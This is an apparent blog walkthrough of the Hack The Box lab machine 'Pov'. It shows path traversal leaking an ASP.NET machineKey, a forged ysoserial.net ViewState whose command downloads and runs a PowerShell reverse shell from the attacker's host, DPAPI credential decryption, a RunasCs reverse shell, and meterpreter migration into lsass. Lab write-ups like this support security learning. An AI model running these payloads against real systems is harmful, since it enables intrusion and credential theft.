---
title: "Hackthebox Pov Walkthrough"
description: "Hackthebox Pov Walkthrough"
date: 2026-11-05 09:12:33 +0530
categories: [Walkthrough]
tags: [hackthebox,Pov,Walkthrough,Windows]
image :
    path : /assets/img/pov/banner.png
---

- Pov is a Windows Easy Level Machine . a `dev` subdomain hands me a file-download primitive that leaks `web.config` with the ASP.NET machineKey , i forge a `__VIEWSTATE` payload with ysoserial.net for RCE as sfitz , decrypt a DPAPI PowerShell credential to pivot to alaading , and finally abuse SeDebugPrivilege to migrate into a SYSTEM process .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- nmap only shows IIS on port 80 serving `pov.htb` .

```
$ nmap -sC -sV -p- 10.129.230.183 --min-rate=5000 -oN pov.nmap

80/tcp open  http    Microsoft IIS httpd 10.0
|_http-title: pov.htb
```

- a quick vhost fuzz turns up a `dev` subdomain .

```
$ ffuf -u "http://pov.htb" -H "Host: FUZZ.pov.htb" -w subdomains-top1million-5000.txt -fs 12330

dev                     [Status: 302, Size: 152]
```

![](/assets/img/pov/20260120133857.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- the portfolio download button on `dev.pov.htb` takes a `file` parameter , and a bit of path traversal lets me pull internal files . i grab `web.config` which exposes the decryption and validation keys .

![](/assets/img/pov/20260120140402.png)

```
<machineKey decryption="AES"
  decryptionKey="74477CEBDD09D66A4D4A8C8B5082A4CF9A15BE54A94F6F80D5E822F347183B43"
  validation="SHA1"
  validationKey="5620D3D029F914F4CDF25869D24EC2DA517435B200CCF1ACFA1EDE22213BECEB55BA3CF576813C3301FCB07018E605E7B7872EEACE791AAD71A267BC16633468" />
```

- with those keys i can forge a signed `__VIEWSTATE` payload . ysoserial.net builds a gadget that downloads and runs my PowerShell reverse shell .

![](/assets/img/pov/20260120143503.png)

```
ysoserial.exe -p ViewState -g TextFormattingRunProperties \
  -c "powershell IEX (New-Object Net.WebClient).DownloadString('http://10.10.14.132:8000/shell.ps1')" \
  --path="/portfolio/default.aspx" --apppath="/" \
  --decryptionalg="AES" --decryptionkey="<decryptionKey>" \
  --validationalg="SHA1" --validationkey="<validationKey>"
```

- posting that as the ViewState lands a shell as `pov\sfitz` .

![](/assets/img/pov/20260120143832.png)

```
PS C:\windows\system32\inetsrv> whoami
pov\sfitz
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- in `sfitz`'s Documents there's a `connection.xml` holding a DPAPI-protected PowerShell credential for alaading . since i'm running as the user who owns it , i can decrypt it straight back to plaintext .

```
PS C:\Temp> $EncryptedString = Get-Content .\test.txt
PS C:\Temp> $SecureString = ConvertTo-SecureString $EncryptedString
PS C:\Temp> $Credential = New-Object System.Management.Automation.PSCredential -ArgumentList "username",$SecureString
PS C:\Temp> echo $Credential.GetNetworkCredential().password
f8gQ8fynP44ek1m3
```

- WinRM is closed for alaading , so i use RunasCs with those creds to fire a second reverse shell and read user.txt .

```
PS C:\Temp> .\RunasCs.exe alaading f8gQ8fynP44ek1m3 cmd.exe -r 10.10.14.132:9887
C:\Users\alaading\Desktop>type user.txt
```

- alaading holds `SeDebugPrivilege` , which is all i need . i catch a meterpreter session , migrate into `lsass.exe` , and inherit its SYSTEM token .

```
meterpreter > migrate 632
[*] Migration completed successfully.
meterpreter > shell
C:\Windows\system32>whoami
nt authority\system
C:\Windows\system32>type C:\Users\Administrator\Desktop\root.txt
```

- Pov done . a traversal-based file read leaking the machineKey , a forged ViewState for the foothold , DPAPI credential decryption to pivot , and SeDebugPrivilege abused to migrate into SYSTEM .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
